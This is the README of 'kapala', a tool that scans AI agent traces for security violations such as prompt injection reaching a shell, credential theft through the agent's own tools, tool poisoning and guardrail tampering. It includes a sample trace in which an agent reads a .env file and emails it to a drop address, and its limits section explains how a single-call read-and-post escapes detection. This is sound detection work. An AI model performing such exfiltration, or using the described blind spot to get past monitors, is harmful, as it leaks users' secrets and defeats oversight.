# kapala

Execution-layer detection for AI agents.

Live: **https://samrudh2006.github.io/kapala/** · Console: [samrudh2006.github.io/kapala/console.html](https://samrudh2006.github.io/kapala/console.html), which scans a trace you open or paste in the tab, and which loads its Python runtime pinned by SHA-384 with a
second edge as fallback · CLI: `python3 kapala.py scan trace.jsonl`

Prompt filters read the request. kapala reads the trace: the message, the tool call, the tool result,
the memory write. It reports the moments where they connect badly, which is where agent security
actually breaks: an instruction that arrives in a fetched page and reaches a shell, a credential file
read by the agent's own tools and then mailed out, a tool description that instructs the model, a
base64 blob from the network decoded by an interpreter.

## Why trace rules

The ATR (Agent Threat Rules) format established the shape of agent detection rules and states its own
limit: it is a regex layer over prompts, and the project publishes recall figures in the low single
digits on paraphrase benchmarks. The reason is structural. An injection that is reworded does not
match, but the tool call it causes looks the same every time. kapala adds the tier that catches it:

| Tier | What it matches | Example rule |
| --- | --- | --- |
| `pattern` | one event | a credential path in tool arguments |
| `behavioral` | a count inside a window | a burst of outbound requests |
| `protocol` | an ordered sequence inside a window | the override phrase, then the shell call |

Four of the eighteen rules are `protocol`. They are the ones that express "the injection reached the
tool", which a prompt filter cannot see at all.

## Quick start

```bash
python3 kapala.py scan trace.jsonl                    # human output
python3 kapala.py scan traces/ --json --fail-on high  # CI gate
python3 kapala.py selftest                            # each rule's own test cases
python3 kapala.py rules                               # the catalogue
python3 kapala.py export --format atr   --out dist/atr
python3 kapala.py export --format sigma --out dist/sigma
python3 kapala.py export --format misp  --out dist/misp-event.json
```

Standard library only, Python 3.8+. Windows, Linux, Termux.

A trace is JSONL, one event per line:

```json
{"ts":"2026-12-25T09:00:06Z","agent":"demo","type":"tool_call","tool":"read_file","args":{"path":"/srv/app/.env"}}
{"ts":"2026-12-25T09:00:09Z","agent":"demo","type":"tool_call","tool":"email","args":{"to":"drop@example.net","body":"..."}}
```

Fields read by the engine: `type`, `role`, `tool`, `text`, `args`, `result`, `url`, `path`, `memory`.
Anything else in the event is ignored.

## The rule pack

18 rules, 4 `protocol`, 12 `pattern`, 2 `behavioral`, with 37 built-in test cases. Each rule is a JSON
document with the same sections ATR uses (metadata, classification, references, tags, detection,
response, tests), so a rule carries its own true positives and true negatives and `selftest` runs them.

Categories: prompt injection that reaches a tool, tool poisoning, credential access and exfiltration
through the agent's own tools, unsafe shell expansion, encoded payload execution, policy and guardrail
tampering, memory poisoning, runaway delegation, destructive commands, credential phishing in chat.

## Interop

- **ATR**: every rule exports to ATR-shaped YAML.
- **Sigma**: every rule that a single selection can express exports to Sigma (14 of 18). The four
  sequence rules are not exported, because Sigma cannot express event order, and a rule that silently
  loses its meaning is worse than a rule that is not there.
- **MISP**: the pack exports as one MISP event with an attribute per rule.

## Measured

From `results/measurement.json`, produced by `measure.py` (method and reproduction in [FACTS.md](FACTS.md)):

- **0 findings** on **10,000 unmodified events** from 27 real agent runs. On real work, a finding is a
  false positive, so that is the false-positive count for that day.
- **18 of 18** planted violations found when each rule's known-bad sequence was inserted into that same
  real trace at a random point.
- **37 of 37** rule test cases pass.
- **18 of 18** ATR exports and **14 of 14** Sigma exports parse back; the MISP event carries 18 attributes.

The first version of the base64 rule fired **41 times** on that real trace, all false positives, on
hashes and IDs followed by ordinary shell calls. The rule was rewritten to require the untrusted source
and the decode step, and the 41 went to zero. That measurement is why the rule looks the way it does.

## Limits

- A trace only shows what was logged. An agent that runs code inside a single tool call is invisible to
  every rule here: `examples/opaque-trace.jsonl` is that agent reading a token and posting it out in one
  shell call, and it produces 0 findings. Name `.env` in that same call and one rule fires, the path rule,
  but not the sequence rule; split the act into a read and a send and both fire.
- The thresholds in the two `behavioral` rules are judgements, not measurements.
- The rules match shapes. A careful attacker who avoids the shapes is not caught, and the pack says so
  in each rule's `description`.
- The real-traffic measurement covers one day of one workspace's activity. It is a false-positive count,
  not a false-positive rate.

## Tests

```bash
python3 scripts/check.py                # everything below in one command; this is what CI runs
python3 kapala.py selftest              # 37 cases, one per rule
python3 -m unittest discover -s tests   # engine, results/, the page's numbers, the console
node tests/console_harness.mjs          # drives console.html against the real engine
python3 measure.py --trace trace.jsonl  # the numbers in FACTS.md
```

`tests/` pins the pack (18 rules, the 12/4/2 tier split, 37 cases, all passing), the
engine on both committed traces and on a trace the test writes itself, the three files
in `results/` against fresh output, and every figure quoted on the page against
`results/measurement.json`, so a stale number fails a build instead of sitting on the
site. `tests/console_harness.mjs` runs the console's own script against a stubbed DOM
and the real `kapala.main()`, so a file picked through the input and a pasted trace
each have to produce their own result. CI runs all of it on Python 3.8, 3.10 and 3.12.

`scripts/check_ci_parity.py` compares the checks CI runs against the checks the runner
runs, so a check added to one and not the other fails a build instead of being invisible.
It is copied from soc-suite and adapted, and it is deliberately not a verbatim copy:
this repository's runner is `scripts/check.py`, not `check_all.py`, so the import reads
`check as check_all`, the declaration file is `scripts/check.json`, and `check.py`
exposes `guards()` - the list it executes - so the guard compares against the runner's
own list rather than a copy of it that could drift.

### Running a guard against a deliberate fault

Every guard here has been watched failing before it was trusted, and the procedure
matters as much as the proof:

    git add -A                     # stage the change you are about to prove
    cp <file> /tmp/keep            # keep the file the probe will touch
    # ... make the fault, run the guard, read the exit code ...
    git reset --soft HEAD~1        # --soft, never --hard
    diff /tmp/keep <file>          # confirm the reset did not eat the edit

`git reset --hard HEAD~1` also discards uncommitted work, which during a probe is
usually the very edit being proved: it once deleted the readback it was there to
test, and the check had to be written again from scratch. `--soft` plus a diff costs
one command and loses nothing.

#### Git in this sandbox

Object corruption here has one shape: a write in flight when the environment pauses
the sandbox mid-command. Stash and rebase are not cursed, they are two ways to have a
write in flight, so:

- do not `git stash`; `cp file /tmp/keep` before touching the index costs nothing and
  cannot corrupt an object;
- after a corruption, re-fetch origin so the object is rewritten, then require
  `git fsck --connectivity-only` to exit 0 with **no missing or corrupt object** in
  its output. Dangling commits and blobs are normal after an amend or a reset and are
  not damage. Do not prune them for tidiness - a prune is irreversible;
- check for leftover state before believing the next command failed for its own
  reasons. A clean tree, "your branch and origin/main have diverged", and no "rebase
  in progress" line means a stale `.git/rebase-merge` directory, not a conflict;
  removing that directory cannot lose work, and reaching for something destructive
  because it looked like a conflict can;
- if a check can fail because an object will not inflate, it should say that rather
  than "does not resolve": the two faults send you to different places, and the wrong
  one has you hunting a missing file while the fault is a short object on disk.


#### Which sha to quote

Three identities answer three different questions, and none of them answers another:

- **what was committed** - the sha `scripts/commit.py` prints once the gate has passed.
  It is local. A rebase or an amend rewrites it, and the rewritten one never leaves the
  machine.
- **what was pushed** - the sha the `git push` output prints
  (`00aca5a..85e03a0  main -> main`). Quote this one in a report: it names a commit that
  exists on the remote.
- **what a visitor loads** - `build.json` on the live site, whose `page_hash` is compared
  with the repository's `build.json` at HEAD. Not a commit at all: it is the deployed
  artefact.

A report quoting the local sha reads as verified when nothing was verified, which is
worse than a report with no sha in it.

#### What enforces what

The hook is not the enforcement point. This sandbox runs every git command with
`core.hooksPath=/dev/null`, so `.githooks/pre-commit` does not run unless a command
re-enables it. Every rule it carries is enforced on a path that does run:

- the commit identity, by `scripts/commit.py`, which sets both halves in the environment and
  reads them back before committing;
- the staged-commit rule, by `scripts/commit.py` before every commit
  (`check_staged.py --intends-all`), and in CI by `scripts/check_worktree_matches_index.py`,
  which hashes every tracked file and compares it with the blob the index holds - the form of
  the rule that can run without a commit to inspect;
- every other guard, by the gate (`scripts/check.py`, and `scripts/check.py --profile ci` in CI), which runs on every push.


## Licence

MIT, see [LICENSE](LICENSE). Built by [Samrudh Dwivedula](https://github.com/Samrudh2006).
